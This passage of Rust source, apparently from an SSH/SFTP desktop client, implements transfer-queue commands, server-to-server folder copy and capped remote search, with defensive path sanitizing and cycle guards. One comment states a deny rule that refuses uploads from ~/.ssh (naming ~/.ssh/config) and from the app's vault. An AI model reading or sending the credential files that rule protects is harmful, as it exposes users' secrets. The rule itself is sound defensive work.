        missing.push(format!("{remote}/"));
    }
    Ok(made)
}

/// The server has refused to create the folder `path`. False when it is there already: it stays
/// as it is, and so does anything else with this name. Else those above it are created first.
async fn create_refused_folder(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
) -> Result<bool, String> {
    match remote_entry(sftp, path).await? {
        Some((EntryKind::Dir, _)) => return Ok(false),
        Some((EntryKind::Symlink, _)) => {
            return Err("a link on the server has this name".to_string())
        }
        Some(_) => return Err("a file on the server has this name".to_string()),
        None => tfq::ensure_remote_dir(sftp, path).await,
    }
    let made = sftp.create_dir(path).await;
    made.map(|()| true).map_err(sftp_error_detail)
}

/// Whether one picked item was queued.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize)]
#[serde(rename_all = "camelCase")]
enum ItemStatus {
    Queued,
    Error,
}

/// The result of one picked item of a `sftp_queue_add` call.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
#[serde(rename_all = "camelCase")]
struct ItemOutcome {
    /// The item as it was picked: the remote path of a download, the local
    /// path of an upload.
    path: String,
    status: ItemStatus,
    /// Transfers queued for it (a folder can be many, or none if it is empty).
    added: usize,
    /// Why nothing was queued for it: a sentence naming the item.
    #[serde(skip_serializing_if = "Option::is_none")]
    error: Option<String>,
    /// What was left out of it, and why.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    warnings: Vec<String>,
}

impl ItemOutcome {
    fn queued(path: &str, added: usize) -> Self {
        Self {
            path: path.to_string(),
            status: ItemStatus::Queued,
            added,
            error: None,
            warnings: Vec::new(),
        }
    }

    fn failed(path: &str, error: String) -> Self {
        Self {
            path: path.to_string(),
            status: ItemStatus::Error,
            added: 0,
            error: Some(error),
            warnings: Vec::new(),
        }
    }
}

impl BatchExpansion {
    /// Record a failed item. Its reason also goes into the warnings (see
    /// [`Self::warnings`]), which renderers that do not read `items` yet
    /// already show.
    fn fail(&mut self, path: &str, error: String) {
        self.errors.push(error.clone());
        self.outcomes.push(ItemOutcome::failed(path, error));
    }

    /// Record a queued item: its jobs, and what its walk left out - the
    /// item's own warnings, and the batch's.
    fn queued(&mut self, path: &str, jobs: Vec<QueuedItem>, notes: Notes) {
        let mut outcome = ItemOutcome::queued(path, jobs.len());
        outcome.warnings = notes.to_vec();
        self.outcomes.push(outcome);
        self.jobs.extend(jobs);
        self.notes.extend(notes);
    }

    /// The `warnings` of the `sftp_queue_add` result: every failed item's
    /// error first, never dropped, then the walks' notes (capped, see
    /// [`Notes`]). The errors used to share the cap with the notes, so the
    /// notes of one big folder (30 skipped links) hid another pick's error.
    fn warnings(&self) -> Vec<String> {
        self.errors
            .iter()
            .cloned()
            .chain(self.notes.to_vec())
            .collect()
    }
}

/// Everything one `sftp_queue_add` call expanded to.
#[derive(Default)]
struct BatchExpansion {
    jobs: Vec<QueuedItem>,
    /// Of an upload: they are not in the queue ([`create_folders`]).
    folders: Vec<LoneFolder>,
    /// Of a download: the paths of those that are new here and have no file to come.
    made: Vec<String>,
    /// Why each failed item failed, one sentence per item.
    errors: Vec<String>,
    /// What the walks left out.
    notes: Notes,
    /// How many of [`ItemCtx::leave_out`] they met. A folder is one.
    left_out: usize,
    outcomes: Vec<ItemOutcome>,
}

/// The error a `sftp_queue_add` call fails with when every item failed (one
/// line per item); `None` when at least one was queued - an empty folder
/// counts - or there were no items.
fn batch_failure(outcomes: &[ItemOutcome]) -> Option<String> {
    let errors: Vec<&str> = outcomes.iter().filter_map(|o| o.error.as_deref()).collect();
    (!outcomes.is_empty() && errors.len() == outcomes.len()).then(|| errors.join("\n"))
}

/// Whether an upload source can be read at all: it exists, and a folder can
/// be listed. (The walk skips what it cannot read, so a missing pick used to
/// vanish without a word.)
fn readable_upload_source(local: &str) -> Result<(), String> {
    let md = std::fs::symlink_metadata(local)
        .map_err(|e| format!("{local}: could not be read ({e})."))?;
    if md.is_dir() {
        std::fs::read_dir(local).map_err(|e| format!("{local}: could not be read ({e})."))?;
    }
    Ok(())
}

/// The `local` and `remote` of one renderer-supplied item; empty when absent.
fn item_paths(item: &serde_json::Value) -> (&str, &str) {
    let field = |key: &str| item.get(key).and_then(|v| v.as_str()).unwrap_or_default();
    (field("local"), field("remote"))
}

/// Expand the upload items of one `sftp_queue_add` call. Blocking (it walks
/// local folders): run it off the async runtime.
fn expand_upload_batch(
    items: &[serde_json::Value],
    ctx: &ItemCtx,
    sensitive: &SensitiveLocations,
) -> BatchExpansion {
    let mut out = BatchExpansion::default();
    for item in items {
        let (local, remote) = item_paths(item);
        if local.is_empty() || remote.is_empty() {
            continue;
        }
        // The read rules (`LocalAccess::Read`): the source must not be in
        // the app data dir (the vault), a system directory or SSHSpan's
        // configuration folder, nor anywhere under `~/.ssh` except a `*.pub`
        // public key. A refused or unreadable pick is that item's result,
        // not the end of the batch: one `~/.ssh/config` among the picks used
        // to queue nothing at all.
        if let Err(e) = validate_sftp_local_path_with(local, LocalAccess::Read, sensitive) {
            out.fail(local, format!("{local}: {}", e.0));
            continue;
        }
        if let Err(e) = readable_upload_source(local) {
            out.fail(local, e);
            continue;
        }
        match expand_upload(std::path::Path::new(local), remote, ctx, sensitive) {
            Ok(walk) => {
                out.queued(local, walk.jobs, walk.notes);
                out.folders.extend(walk.folders);
                out.left_out += walk.left_out;
            }
            Err(why) => out.fail(local, format!("{local}: {why}")),
        }
    }
    out
}

/// The local half of [`expand_download_batch`] (blocking filesystem work):
/// create `dest` only if some item has something to download, anchor every
/// local path at its canonical form, and turn each prepared item into jobs.
fn materialize_download_batch(
    prepared: Vec<(String, Result<Prepared, String>)>,
    dest: &std::path::Path,
    ctx: &ItemCtx,
    sensitive: &SensitiveLocations,
) -> Result<BatchExpansion, String> {
    let wanted = prepared
        .iter()
        .any(|(_, r)| matches!(r, Ok(Prepared::File { .. }) | Ok(Prepared::Folder(_))));
    // Anchor every queued local path at the canonical destination: the
    // remote names are joined onto this root and the result is verified to
    // stay under it.
    let root = if wanted {
        let _ = std::fs::create_dir_all(dest);
        Some(canonical(dest).map_err(|e| {
            format!(
                "The download folder {} cannot be used ({e}) - choose another folder.",
                dest.display()
            )
        })?)
    } else {
        None
    };
    let mut out = BatchExpansion::default();
    for (remote, result) in prepared {
        match (result, &root) {
            (Err(e), _) => out.fail(&remote, e),
            (Ok(Prepared::Skip(why)), _) => out.fail(&remote, why),
            (Ok(prepared), Some(root)) => {
                let mut expanded = ExpandedDownload::default();
                // A refused item made nothing: no jobs, no notes.
                match materialize_download(prepared, root, ctx, sensitive, &mut expanded) {
                    Some(why) => out.fail(&remote, why),
                    None => {
                        out.made.extend(expanded.folders);
                        out.left_out += expanded.left_out;
                        out.queued(&remote, expanded.items, expanded.notes);
                    }
                }
            }
            // `wanted` was true for every File/Folder, so a root exists.
            (Ok(_), None) => unreachable!("a destination is created for every item to download"),
        }
    }
    Ok(out)
}

/// Expand the download items of one `sftp_queue_add` call into `dest`.
async fn expand_download_batch(
    sftp: &crate::sftp::session::SftpSession,
    items: &[serde_json::Value],
    dest: &std::path::Path,
    ctx: ItemCtx,
    sensitive: Arc<SensitiveLocations>,
) -> Result<BatchExpansion, String> {
    // The remote half for EVERY item first: one picked folder that cannot be
    // listed used to fail the whole call after the local folders of the
    // items before it had been created. Now it is that item's error, nothing
    // local is made for it, and the destination itself is only created once
    // there is something to put in it.
    let mut prepared: Vec<(String, Result<Prepared, String>)> = Vec::new();
    for item in items {
        let (_, remote) = item_paths(item);
        if remote.is_empty() {
            continue;
        }
        let result = prepare_download(sftp, remote, &ctx.leave_out).await;
        prepared.push((remote.to_string(), result));
    }
    // The local half - creating folders, checking every local path - is
    // filesystem work: off the async runtime, in one blocking task.
    let dest = dest.to_path_buf();
    let mut out = tokio::task::spawn_blocking(move || {
        materialize_download_batch(prepared, &dest, &ctx, &sensitive)
    })
    .await
    .map_err(|e| format!("preparing the download failed: {e}"))??;
    // Two remote names can map to one local path (sanitising `back:up`
    // and `back_up`, or `README` / `readme` on a case-insensitive disk,
    // which any destination might be): the second job would find its name
    // taken (A7-57).
    for note in dedupe_local_targets(&mut out.jobs) {
        out.notes.push(note);
    }
    Ok(out)
}

#[tauri::command]
pub fn sftp_queue_list(app: AppHandle) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    emit_queue(&app);
    Ok(serde_json::json!({ "ok": true }))
}

// The commands that change jobs take any number of them, and run on a worker thread
// (`async`): on the main one the window would wait for the save of all the rows. All of them
// refuse while the vault is locked, because the files can go on then.

/// Cancel transfers that are not over. With `remove` they leave the list; without it
/// they are listed as cancelled.
#[tauri::command(async)]
pub fn sftp_queue_cancel(
    app: AppHandle,
    job_ids: Vec<u64>,
    remove: bool,
) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    tfq::cancel_jobs(&app, &job_ids, remove);
    Ok(serde_json::json!({ "ok": true }))
}

/// Cancel every transfer that is not over and take it off the list. Files that a
/// "Send to" still finds in its folder do not come any more.
#[tauri::command(async)]
pub fn sftp_queue_cancel_all(app: AppHandle) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    tfq::cancel_all(&app);
    Ok(serde_json::json!({ "ok": true }))
}

/// Take transfers that are over off the list.
#[tauri::command(async)]
pub fn sftp_queue_remove(app: AppHandle, job_ids: Vec<u64>) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    tfq::remove_jobs(&app, &job_ids);
    Ok(serde_json::json!({ "ok": true }))
}

#[tauri::command(async)]
pub fn sftp_queue_retry(app: AppHandle, job_ids: Vec<u64>) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    tfq::retry_jobs(&app, &job_ids);
    Ok(serde_json::json!({ "ok": true }))
}

/// The page's answer to "this file already exists".
fn answer_word(word: &str) -> Result<OnExists, String> {
    OnExists::parse(word)
        .filter(|choice| *choice != OnExists::Ask)
        .ok_or_else(|| format!("Unknown action {word:?} for a file that already exists."))
}

/// Answer the question about a file that exists already (see [`tfq::answer`]).
#[tauri::command(async)]
pub fn sftp_queue_answer(
    app: AppHandle,
    question_id: u64,
    on_exists: String,
    new_name: Option<String>, // with "rename"
    rest: bool,               // also for the other files of this transfer
) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    let on_exists = answer_word(&on_exists).map_err(CmdError)?;
    tfq::answer(&app, question_id, on_exists, new_name.as_deref(), rest).map_err(CmdError)?;
    Ok(serde_json::json!({ "ok": true }))
}

/// Suspend transfers without losing their place: the worker of an active job stops
/// and its `.part` is left where it stands, so resuming continues rather than
/// restarting. Distinct from cancel, which abandons the partial.
#[tauri::command(async)]
pub fn sftp_queue_pause(app: AppHandle, job_ids: Vec<u64>) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    tfq::pause_jobs(&app, Some(&job_ids));
    Ok(serde_json::json!({ "ok": true }))
}

#[tauri::command(async)]
pub fn sftp_queue_resume(app: AppHandle, job_ids: Vec<u64>) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    tfq::resume_jobs(&app, Some(&job_ids));
    Ok(serde_json::json!({ "ok": true }))
}

#[tauri::command(async)]
pub fn sftp_queue_pause_all(app: AppHandle) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    tfq::pause_all(&app);
    Ok(serde_json::json!({ "ok": true }))
}

#[tauri::command(async)]
pub fn sftp_queue_resume_all(app: AppHandle) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    tfq::resume_all(&app);
    Ok(serde_json::json!({ "ok": true }))
}

/// Cap total transfer throughput across every worker. 0 means unlimited.
/// Takes effect on in-flight transfers, not just newly started ones.
#[tauri::command]
pub fn sftp_queue_set_rate_limit(
    app: AppHandle,
    bytes_per_sec: u64,
) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    tfq::set_rate_limit(&app, bytes_per_sec);
    Ok(serde_json::json!({ "ok": true }))
}

/// Clear one list of ended transfers: `list` is "failed" or "done".
#[tauri::command(async)]
pub fn sftp_queue_clear_finished(
    app: AppHandle,
    list: tfq::EndedList,
) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    q_clear(&app, list);
    Ok(serde_json::json!({ "ok": true }))
}

/// Server-to-server copy ("Send to <server>"): enqueue one ServerCopy job
/// that downloads from the source session and uploads to the target session,
/// each on its own FRESH SFTP channel (the interactive browse sessions are
/// never used - some servers fail reads on the long-lived channel with
/// SSH_FX_FAILURE). The transfer queue panel shows progress; a temp staging
/// file is created by the worker and always removed on completion.
///
/// Directories are expanded recursively into per-file jobs (a directory
/// cannot be read as a file - reading one fails at offset 0). Each child file
/// keeps the folder structure under `<target_dir>/<dir-name>/...`. Directory
/// names come from the source server's listing, so every remote path segment
/// is passed through `sanitize_remote_name` before it is joined into the
/// target path (defense-in-depth against a hostile source server planting
/// `..` segments in the destination path).
#[tauri::command]
pub async fn sftp_server_copy(
    app: AppHandle,
    from_session_id: String,
    remote: String,
    target_session_id: String,
    target_dir: String,
) -> CmdResult<serde_json::Value> {
    require_unlocked(&app)?;
    server_copy(app, from_session_id, remote, target_session_id, target_dir).await
}

/// What [`sftp_server_copy`] does when the vault is unlocked. For any runtime, so that
/// a test can run it.
pub(crate) async fn server_copy<R: tauri::Runtime>(
    app: AppHandle<R>,
    from_session_id: String,
    remote: String,
    target_session_id: String,
    target_dir: String,
) -> CmdResult<serde_json::Value> {
    let on_exists = tfq::choice_in_settings(&app, JobKind::ServerCopy);
    if from_session_id == target_session_id {
        return Err(CmdError(
            "Source and target are the same connection.".into(),
        ));
    }
    if remote.is_empty() || target_dir.is_empty() {
        return Err(CmdError(
            "Source path and target directory are required.".into(),
        ));
    }
    let registry = app.state::<StdArc<SessionRegistry>>();
    let server_name = |sid: &str| {
        registry
            .list()
            .into_iter()
            .find(|(id, _, _, _, _)| id == sid)
            .map(|(_, name, _, _, _)| name)
    };
    let Some(source_server) = server_name(&from_session_id) else {
        return Err(CmdError("Source session not found.".into()));
    };
    let Some(target_server) = server_name(&target_session_id) else {
        return Err(CmdError("Target session not found.".into()));
    };

    // The files are queued while the folder is still being read, also after a lock.
    let collecting = tfq::collecting(
        &app,
        vec![from_session_id.clone(), target_session_id.clone()],
        false,
    );
    // Open a fresh channel to the source to stat + walk (mirrors expand_download).
    let sftp = crate::sftp::queue::open_transfer_channel(&app, &from_session_id)
        .await
        .map_err(CmdError)?;
    let is_dir = server_copy_root_is_dir(&sftp, &remote)
        .await
        .map_err(CmdError)?;

    let name = remote.rsplit('/').next().unwrap_or("file");
    let base_target = format!("{}/{}", target_dir.trim_end_matches('/'), name);

    if is_dir {
        let to_session_id = target_session_id.clone();
        // Stream the walk: enqueue per-file jobs in batches as the tree is
        // scanned so transfers start immediately (workers run in parallel with
        // the walk) instead of waiting for a full scan of a huge tree. The
        // command returns after the scan completes; scan errors surface here
        // while already-queued jobs keep running.
        let found = SendWalk {
            leave_out: LeaveOut::in_settings(&app),
            ..SendWalk::default()
        };
        let enqueue = |batch: Vec<QueuedItem>| {
            tfq::enqueue_more(&app, batch, &collecting)
                .map_err(|why| format!("The rest of {remote} is not sent. {why}"))
        };
        let walk = expand_server_copy(
            &enqueue,
            &sftp,
            remote.clone(),
            base_target.clone(),
            from_session_id,
            source_server,
            target_session_id,
            target_server,
            on_exists,
            &found,
        );
        // Progress-aware bound, not a flat wall-clock cap: a large tree on a
        // slow-but-advancing source (e.g. mailcow-dockerized) must not be
        // killed just because the whole scan takes longer than a fixed
        // ceiling. The walk streams batches into the queue; `found` only
        // advances on each enqueue and each folder without files, so a STALLED
        // scan stops advancing it. Poll for progress: abort only when nothing
        // new was found for SCAN_STALL_WINDOW, otherwise let a long scan run.
        const SCAN_STALL_WINDOW: std::time::Duration = std::time::Duration::from_secs(60);
        tokio::pin!(walk);
        let mut last_count = 0usize;
        let mut stalled_since: Option<std::time::Instant> = None;
        let walk_result = loop {
            tokio::select! {
                res = &mut walk => break Some(res),
                _ = tokio::time::sleep(std::time::Duration::from_secs(2)) => {
                    let n = found.count();
                    if n != last_count {
                        last_count = n;
                        stalled_since = None; // progress made; reset the stall clock
                    } else {
                        let since = stalled_since.get_or_insert_with(std::time::Instant::now);
                        if since.elapsed() >= SCAN_STALL_WINDOW {
                            break None; // genuinely stalled - abort the walk
                        }
                    }
                }
            }
        };
        match walk_result {
            Some(Ok(_)) => {}
            Some(Err(e)) => return Err(CmdError(e)),
            None => {
                let n = found.files();
                return Err(CmdError(if n > 0 {
                    format!(
                        "Folder scan stalled after {n} file(s) (source server unresponsive); \
                         {n} already-queued transfer(s) are still running."
                    )
                } else {
                    "Folder scan stalled (source server unresponsive).".into()
                }));
            }
        }
        let folders = std::mem::take(&mut *found.folders.lock().unwrap());
        let (mut made, mut notes) = (Vec::new(), found.skipped(&remote));
        if !folders.is_empty() {
            enqueue(Vec::new()).map_err(CmdError)?; // an error if all was cancelled meanwhile
            match tfq::open_transfer_channel(&app, &to_session_id).await {
                Ok(target) => {
                    let q = app.state::<tfq::TransferQueue>();
                    let create =
                        create_folders(&q, &collecting, &target, &folders, "Send to", &mut notes);
                    made = create.await.map_err(|why| CmdError(why.into()))?;
                }
                Err(why) => {
                    for (from, _) in &folders {
                        notes.push(format!("skipped {from}: {why}"));
                    }
                }
            }
        }
        return Ok(serde_json::json!({
            "ok": true, "target": base_target, "added": found.files(), "folders": made,
            "leftOut": found.left_out.load(Ordering::SeqCst), "paused": collecting.holds(), "warnings": notes.into_vec(),
        }));
    }

    // Single file: enqueue one job (worker stats it on a fresh channel).
    tfq::enqueue_more(
        &app,
        vec![QueuedItem {
            kind: JobKind::ServerCopy,
            session_id: from_session_id,
            server_name: source_server,
            local_path: String::new(), // no user-visible local path; worker stages a temp file
            remote_path: remote,
            size: 0, // stat'd by the worker on a fresh channel
            on_exists,
            agreed: None,
            preserve_ts: None, // preserve not threaded through Send to (yet)
            target: Some(tfq::ServerCopyTarget {
                session_id: target_session_id,
                server_name: target_server,
                remote_path: base_target.clone(),
            }),
        }],
        &collecting,
    )
    .map_err(CmdError)?;
    Ok(serde_json::json!({ "ok": true, "target": base_target, "added": 1 }))
}

/// Where the walk of a "Send to" ends: so many files and folders without files.
const MAX_SENT: usize = 10_000;

/// What the walk of a "Send to" has found so far.
#[derive(Default)]
struct SendWalk {
    /// The folders that it has entered.
    visited: std::sync::Mutex<std::collections::HashSet<String>>,
    /// How many files are queued.
    files: std::sync::atomic::AtomicUsize,
    /// Those above others come first.
    folders: std::sync::Mutex<Vec<LoneFolder>>,
    /// Not sent, and how many of them there were. A folder is one.
    leave_out: LeaveOut,
    left_out: std::sync::atomic::AtomicUsize,
    /// What else is not sent.
    notes: std::sync::Mutex<Notes>,
    /// It has found as much as it may, and did not look at the rest.
    cut_off: std::sync::atomic::AtomicBool,
}

impl SendWalk {
    /// What is not sent of `root`, but for the names to leave out. That there is a rest comes
    /// first, because only so many notes are kept.
    fn skipped(&self, root: &str) -> Notes {
        let mut notes = Notes::default();
        if self.cut_off.load(Ordering::SeqCst) {
            notes.push(format!(
                "{root} has more than {MAX_SENT} files and empty folders. The rest is not sent."
            ));
        }
        notes.extend(std::mem::take(&mut *self.notes.lock().unwrap()));
        notes
    }

    fn queued(&self, files: usize) {
        self.files.fetch_add(files, Ordering::SeqCst);
    }

    fn files(&self) -> usize {
        self.files.load(Ordering::SeqCst)
    }

    /// The files, and the folders without any: a tree of nothing but folders has an end too.
    fn count(&self) -> usize {
        self.files() + self.folders.lock().unwrap().len()
    }
}

/// Recursively expand a remote directory into per-file ServerCopy jobs,
/// ENQUEUING them in batches as the walk proceeds so transfers start
/// immediately and overlap the scan (a full scan-then-enqueue of a huge tree
/// reads as a frozen "Sending..." on a slow link). Returns whether there is a
/// file in it or below it. A folder without one goes to `found.folders`.
///
/// Child names come from the source server's directory listing
/// (attacker-influenceable on a hostile source), so each segment is sanitized
/// before joining into the target path. Entry type/size come from the
/// listing's own attributes - no per-file round-trip stat.
///
/// Robustness guards (a naive walk freezes on real-world trees):
/// - Symlinks are classified from the listing and skipped, never followed (a
///   followed link can point to an ancestor → infinite recursion).
/// - A path-prefix visited-set breaks directory cycles that survive the above.
/// - A hard cap on files and folders without files prevents a pathological tree
///   from flooding the queue and the target.
/// - An error of `enqueue` ends the walk: the user cancelled all transfers, or the
///   connection closed.
#[allow(clippy::too_many_arguments)]
fn expand_server_copy<'a>(
    enqueue: &'a (dyn Fn(Vec<QueuedItem>) -> Result<(), String> + Send + Sync),
    sftp: &'a crate::sftp::session::SftpSession,
    remote_dir: String,
    target_base: String,
    from_session_id: String,
    source_server: String,
    target_session_id: String,
    target_server: String,
    on_exists: OnExists,
    found: &'a SendWalk,
) -> Pin<Box<dyn Future<Output = Result<bool, String>> + Send + 'a>> {
    Box::pin(async move {
        const FLUSH_EVERY: usize = 64; // enqueue this many files at a time
                                       // Cycle guard: don't re-enter a directory we've already walked.
        {
            let mut seen = found.visited.lock().unwrap();
            if !seen.insert(remote_dir.clone()) {
                log::warn!("[sshspan-sftp] send-to: cycle detected at {remote_dir}, skipping");
                return Ok(false);
            }
        }
        let place = found.folders.lock().unwrap().len();
        let mut has_file = false;
        let mut entries = sftp
            .read_dir(&remote_dir)
            .await
            .map_err(|e| format!("list {remote_dir}: {e}"))?;
        let mut batch: Vec<QueuedItem> = Vec::new();
        while let Some(entry) = entries.next() {
            if found.count() >= MAX_SENT {
                found.cut_off.store(true, Ordering::SeqCst);
                has_file = true; // not known: it must not arrive as an empty one
                break;
            }
            let name = entry.file_name();
            if name == "." || name == ".." {
                continue;
            }
            if found.leave_out.has(&name) {
                found.left_out.fetch_add(1, Ordering::SeqCst);
                continue;
            }
            // The source is read under its REAL name; only the target gets
            // the sanitized one. (The source path used the sanitized name, so
            // any name that needed sanitizing - `back:up` - was read from a
            // file that does not exist.)
            let child_remote = join_remote(&remote_dir, &name);
            let skip = |why: String| found.notes.lock().unwrap().push(why);
            let Some(safe) = sanitize_remote_name(&name) else {
                skip(format!("skipped {child_remote}: its name cannot be sent"));
                continue;
            };
            let child_target = format!("{}/{}", target_base.trim_end_matches('/'), safe);
            // Classify from the listing's own attributes (symlink-aware): no
            // per-file stat round-trip, except on a server that leaves the
            // type bits out (see `classify_untyped`) - every entry there used
            // to be copied as a file, folders and links included.
            let md = entry.metadata();
            let (kind, why) = match classify_attrs(&md) {
                Some(kind) => (kind, None),
                None => classify_untyped(sftp, &child_remote).await,
            };
            match kind {
                EntryKind::Dir | EntryKind::File => {}
                EntryKind::Symlink => {
                    skip(format!(
                        "skipped {child_remote}: symbolic links are not followed"
                    ));
                    continue;
                }
                // A pipe's read blocks the source server; a device is no file.
                EntryKind::Other => {
                    skip(format!(
                        "skipped {child_remote}: not a regular file or folder"
                    ));
                    continue;
                }
                EntryKind::Unknown => {
                    skip(unknown_kind_note(&child_remote, why.as_deref()));
                    continue;
                }
            }
            if kind == EntryKind::Dir {
                // Flush pending files before recursing so ordering stays
                // breadth-friendly and the queue keeps filling.
                if !batch.is_empty() {
                    found.queued(batch.len());
                    enqueue(std::mem::take(&mut batch))?;
                }
                has_file |= expand_server_copy(
                    enqueue,
                    sftp,
                    child_remote,
                    child_target,
                    from_session_id.clone(),
                    source_server.clone(),
                    target_session_id.clone(),
                    target_server.clone(),
                    on_exists,
                    found,
                )
                .await?;
            } else {
                // A regular file.
                has_file = true;
                batch.push(QueuedItem {
                    kind: JobKind::ServerCopy,
                    session_id: from_session_id.clone(),
                    server_name: source_server.clone(),
                    local_path: String::new(),
                    remote_path: child_remote,
                    size: md.size.unwrap_or(0),
                    on_exists,
                    agreed: None,
                    preserve_ts: None,
                    target: Some(tfq::ServerCopyTarget {
                        session_id: target_session_id.clone(),
                        server_name: target_server.clone(),
                        remote_path: child_target,
                    }),
                });
                if batch.len() >= FLUSH_EVERY {
                    found.queued(batch.len());
                    enqueue(std::mem::take(&mut batch))?;
                }
            }
        }
        if !batch.is_empty() {
            found.queued(batch.len());
            enqueue(batch)?;
        }
        if !has_file {
            let lone = (remote_dir, target_base);
            found.folders.lock().unwrap().insert(place, lone);
        }
        Ok(has_file)
    })
}

/// Whether the path a "Send to" starts from is a folder (walked) or a file
/// (one job) - settled like any picked path (see [`picked_root_kind`]); a
/// pipe, socket or device, or a path whose type cannot be told, is refused.
async fn server_copy_root_is_dir(
    sftp: &crate::sftp::session::SftpSession,
    remote: &str,
) -> Result<bool, String> {
    let md = sftp
        .metadata(remote)
        .await
        .map_err(|e| format!("stat {remote}: {e}"))?;
    match picked_root_kind(sftp, remote, &md).await {
        EntryKind::Dir => Ok(true),
        EntryKind::File | EntryKind::Symlink => Ok(false),
        EntryKind::Other => Err(format!(
            "{remote} is not a regular file or folder (a pipe, socket or device), so it cannot be sent."
        )),
        EntryKind::Unknown => Err(format!(
            "The server does not say whether {remote} is a file or a folder, so it cannot be sent."
        )),
    }
}

// ─── recursive remote search ───────────────────────────────────────────────

/// Result cap for [`sftp_search`] - the UI cannot usefully show more.
const SEARCH_MAX_MATCHES: usize = 500;
/// Entry cap for [`sftp_search`]'s walk. The match cap alone does not bound
/// anything: the server chooses the tree and the `is_dir` flag on every entry
/// it reports, so a tree full of NON-matching names (or one where every entry
/// claims to be a directory) never reaches 500 matches and the walk runs until
/// the session dies. `sftp_dir_size` has had an entry ceiling and a deadline
/// since it was written; search had neither.
const SEARCH_MAX_ENTRIES: usize = 200_000;
/// Wall-clock cap for [`sftp_search`]'s walk.
const SEARCH_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(120);
/// Ceiling on the renderer-supplied `max_depth`. The UI never offers more
/// than a few levels, and an unclamped `u32` from the untrusted side of the
/// IPC boundary is just another way to ask for an unbounded walk.
const SEARCH_MAX_DEPTH: u32 = 32;

/// Pure cap check for [`sftp_search`]'s walk, pulled out of the async loop so
/// the stop condition can be unit-tested without a live session. Mirrors
/// [`dir_size_capped`].
fn search_capped(matched: usize, scanned: usize, elapsed: std::time::Duration) -> bool {
    matched > SEARCH_MAX_MATCHES || scanned >= SEARCH_MAX_ENTRIES || elapsed >= SEARCH_TIMEOUT
}

/// Delivers one `sftp-search` event payload: the app's `emit` in production, a
/// collector in the tests.
type SearchEmit = Arc<dyn Fn(serde_json::Value) + Send + Sync>;

/// Everything one search walk shares across its recursion.
struct SearchRun {
    sftp: Arc<crate::sftp::session::SftpSession>,
    emit: SearchEmit,
    session_id: String,
    /// Echoed in EVERY event of this search so the renderer can tell
    /// overlapping searches apart and ignore a stale one (A7-21). `None` only
    /// for a caller that sent no id; the events then carry `null`.
    search_id: Option<String>,
    needle: String,
    max_depth: u32,
    /// Raised by `sftp_search_cancel`, by a newer search of the same session,
    /// by closing the tab and by locking the vault.
    cancel: Arc<std::sync::atomic::AtomicBool>,
    matched: std::sync::atomic::AtomicUsize,
    scanned: std::sync::atomic::AtomicUsize,
    capped: std::sync::atomic::AtomicBool,
    started: std::time::Instant,
}

impl SearchRun {
    fn cancelled(&self) -> bool {
        self.cancel.load(Ordering::SeqCst)
    }

    /// Stop walking: a cap was hit or the search was cancelled.
    fn stopped(&self) -> bool {
        self.capped.load(Ordering::SeqCst) || self.cancelled()
    }

    fn match_event(
        &self,
        path: &str,
        name: &str,
        md: &russh_sftp::protocol::FileAttributes,
    ) -> serde_json::Value {
        serde_json::json!({
            "sessionId": self.session_id, "searchId": self.search_id,
            "path": path, "name": name, "isDir": md.is_dir(),
            "size": md.size.unwrap_or(0),
            "modifiedMs": md.mtime.map(|s| (s as i64) * 1000),
            "done": false,
        })
    }

    fn done_event(&self) -> serde_json::Value {
        serde_json::json!({
            "sessionId": self.session_id, "searchId": self.search_id, "done": true,
            "matched": self.matched.load(Ordering::SeqCst).min(SEARCH_MAX_MATCHES),
            "scanned": self.scanned.load(Ordering::SeqCst),
            "capped": self.capped.load(Ordering::SeqCst),
            "cancelled": self.cancelled(),
        })
    }
}

/// Recursive walker emitting per-result `sftp-search` events with the session
/// and search ids. Bounded by [`search_capped`] (results, entries scanned and
/// wall-clock time, whichever is hit first) and stopped by the cancel flag.
fn walk_search(
    run: Arc<SearchRun>,
    dir: String,
    depth: u32,
) -> Pin<Box<dyn Future<Output = ()> + Send>> {
    Box::pin(async move {
        if depth > run.max_depth || run.stopped() {
            return;
        }
        let mut entries = match run.sftp.read_dir(&dir).await {
            Ok(e) => e,
            Err(_) => return,
        };
        while let Some(entry) = entries.next() {
            if run.stopped() {
                return;
            }
            let name = entry.file_name().to_string();
            if name == "." || name == ".." {
                continue;
            }
            // Budget check per ENTRY. Previously this only fired on a match,
            // so a tree of non-matching names walked forever.
            let seen = run.scanned.fetch_add(1, Ordering::SeqCst) + 1;
            if search_capped(
                run.matched.load(Ordering::SeqCst),
                seen,
                run.started.elapsed(),
            ) {
                run.capped.store(true, Ordering::SeqCst);
                return;
            }
            let full = join_remote(&dir, &name);
            let md = entry.metadata();
            if name.to_lowercase().contains(&run.needle) {
                let m = run.matched.fetch_add(1, Ordering::SeqCst) + 1;
                if m > SEARCH_MAX_MATCHES {
                    run.capped.store(true, Ordering::SeqCst);
                    return;
                }
                (run.emit)(run.match_event(&full, &name, &md));
            }
            if md.is_dir() {
                walk_search(run.clone(), full, depth + 1).await;
            }
        }
    })
}

/// Walk `root` and finish with the `{done:true}` summary - which, for a
/// cancelled search, says so (`cancelled: true`) so a "Stop" button can settle
/// its status line.
async fn run_search(run: Arc<SearchRun>, root: String) {
    walk_search(run.clone(), root, 0).await;
    (run.emit)(run.done_event());
}

/// Recursively search under `root_path` for entries whose name contains
/// `query` (case-insensitive). Streams `sftp-search` events; ends with a
/// `{done:true}` summary.
///
/// Every event carries `searchId` (the optional argument; `null` when the
/// caller sent none). One search per session at a time: starting another
/// cancels the previous walk, which then ends with a `cancelled: true`
/// summary - a renderer must ignore events whose `searchId` is not the
